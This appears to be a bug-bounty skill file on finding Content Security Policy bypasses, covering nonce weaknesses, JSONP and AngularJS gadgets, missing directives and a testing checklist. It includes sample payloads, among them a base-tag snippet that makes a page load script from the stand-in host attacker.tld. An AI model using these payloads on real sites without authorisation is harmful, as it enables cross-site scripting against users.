---
name: bb-csp-bypass
description: "Beating CSP after injection: JSONP gadgets, nonce reuse, directive gaps."
---

# CSP Bypass — Bug Bounty Skill

## Overview

A Content Security Policy is a defence-in-depth control against injected script. Reviewing one is less
about listing weak directives than about a single judgment:

> **If an attacker gets markup onto this page, does the policy stop the script from running?**

That reframing settles the severity in both directions:

- A permissive policy on a page with a **real injection vector** turns a mitigated XSS bug into an
  exploitable one — a genuine finding.
- The same policy on a page with **no injection sink** is defence-in-depth worth hardening, but not an
  exploit.
- A policy that *looks* weak — an inline allowance sitting next to a nonce — is often **not weak at all**,
  because the browser ignores the legacy allowance when the nonce is present. Read the directive
  interaction, not just the directive.

## Techniques & Methodology

### 1. Establish whether there is an injection sink first

A CSP bypass is only a finding on a page where you can influence markup. Identify the injection vector on
the covered pages, then ask what an injected script could still do.

### 2. Read the policy against the pages it protects

Note the directive set and, for each page you have an injection on, which directive applies. A policy is
per-response, so a strong policy on the login page says nothing about the page with the sink.

### 3. Check for over-broad and bypassable sources

- A `script-src` of a **wildcard**, an any-host scheme (`https:`), or `data:` lets an attacker load or
  inline script freely.
- A **specific allowlist is only as strong as its weakest host.** One host that serves attacker-shaped
  script through a callback endpoint, hosts arbitrary user content, or is a **known script gadget**
  (an AngularJS/JSONP library, an analytics endpoint with a callback parameter) is an allowlist bypass
  even though it looks constrained.
- `unsafe-inline` present **without** a nonce or hash is the classic weakness.
- `unsafe-eval` widens every `eval`-shaped sink.

### 4. Check nonce quality and the directives that guard a nonce policy

A nonce is only protection if it is **unpredictable and single-use**:

- A static, reused, short, or input-reflected nonce is bypassable.
- A nonce policy is **undone by omission elsewhere**:
  - a missing `base-uri` lets an injected `<base>` element re-point relative script URLs around the nonce,
  - a missing `object-src` leaves a plugin-based script vector open,
  - a missing `form-action` allows form exfiltration from an injected form.
- A strong nonce policy makes the host allowlist largely irrelevant, which is the intended shape.

### 5. Check for gadget-based bypasses of a strict policy

Even without `unsafe-inline`, an allowlisted host can be the bypass when it exposes a **script gadget**:
a JSONP endpoint, an AngularJS library with `ng-app` auto-bootstrap, a library that reads a DOM element's
content as code, or a hosted script that evaluates a URL fragment. The mistake to avoid is treating a
host allowlist as sufficient — check what each allowed host will actually execute.

### 6. Check report-only versus enforced

A `Content-Security-Policy-Report-Only` header alongside an enforced one means the enforced policy is
what applies. Do not report the report-only policy's contents as the live control.

## Payload / Script Library

Directives to inspect:

```
script-src 'unsafe-inline'            # inline scripts allowed
script-src 'unsafe-eval'              # eval-shaped sinks allowed
script-src *                          # any host
script-src https:                     # any HTTPS host
script-src data:                      # data URLs as script
script-src 'nonce-<value>'            # check unpredictability and reuse
base-uri                              # missing -> <base> can re-point relative URLs
object-src                            # missing -> plugin vector
form-action                           # missing -> form exfiltration
frame-ancestors                       # framing (see the clickjacking file)
```

Gadget hosts to check against an allowlist:

```
# JSONP endpoints (any host with a callback parameter)
https://allowed.tld/api/jsonp?callback=alert

# AngularJS on an allowed CDN, with ng-app auto-bootstrap
# a library that reads element content and evaluates it
```

`base-uri` bypass shape (when `base-uri` is absent and inline injection exists):

```html
<base href="https://attacker.tld/">
<script src="/app.js"></script>   <!-- now resolves to attacker.tld/app.js -->
```

## Tools

- **Browser DevTools console** — the CSP violation messages name the exact directive that blocked you,
  which is the fastest way to map the policy.
- **Google CSP Evaluator** — analyses a policy and flags bypassable sources and gadget risks.
- **Burp Suite** — inspect the header per response; note that the policy differs between pages.
- **A gadget-hunting reference** — for known script gadgets in common allowlisted libraries.

## Testing Checklist

- [ ] Confirm an injection sink exists on the page covered by the policy.
- [ ] Read the policy per response, not per application.
- [ ] Check for wildcard, scheme-wide, and `data:` script sources.
- [ ] Check for `unsafe-inline` without a nonce or hash, and for `unsafe-eval`.
- [ ] Assess each allowlisted host for a script gadget (JSONP, AngularJS, content-evaluating libs).
- [ ] Check nonce unpredictability and reuse.
- [ ] Check for missing `base-uri`, `object-src` and `form-action`.
- [ ] Confirm which policy is enforced versus report-only.
- [ ] Demonstrate the bypass only where a sink exists.

## Notes & Edge Cases

- **No sink means no finding.** A permissive policy on a page you cannot inject into is a hardening
  recommendation, not an exploit. Report it as such or not at all.
- **A nonce neutralises a co-present `unsafe-inline`.** Browsers ignore the legacy allowance when a nonce
  or hash is present — so "unsafe-inline is set" is not the finding unless you check for the nonce.
- **The host allowlist is only as strong as its weakest host.** A single gadget-hosting domain defeats a
  policy that otherwise looks strict. Check each allowed host rather than counting them.
- **Missing `base-uri` is the subtlest bypass.** An injected `<base>` re-points every relative script URL
  on the page, defeating a nonce-based policy without touching the nonce.
- **Report-only headers are not the control.** Note which policy is enforced.
- **A CSP bypass is a working XSS.** Once you have a sink and a bypass, the finding is cross-site
  scripting — write it up as XSS with the policy detail as the reason it was reachable, not as a separate
  CSP issue.
- **Check `frame-ancestors` in the same pass** — it is the other browser-enforced control on the same
  response, and a weak policy plus a permissive cross-origin decision often compound.
